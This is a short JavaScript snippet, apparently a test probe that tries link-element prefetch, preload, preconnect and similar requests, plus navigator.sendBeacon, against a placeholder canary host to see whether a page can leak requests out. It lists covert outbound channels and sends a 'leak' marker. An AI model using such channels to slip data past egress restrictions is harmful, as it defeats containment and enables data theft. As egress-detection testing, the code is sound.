// <link> stylesheet / prefetch / preload / dns-prefetch, plus navigator.sendBeacon.
for (const rel of ['stylesheet', 'prefetch', 'preload', 'dns-prefetch', 'preconnect', 'icon']) {
  const l = document.createElement('link'); l.rel = rel; l.as = 'fetch';
  l.href = '__CANARY__/link-' + rel; document.head.appendChild(l);
}
try { navigator.sendBeacon('__CANARY__/beacon', 'leak'); } catch (e) {}
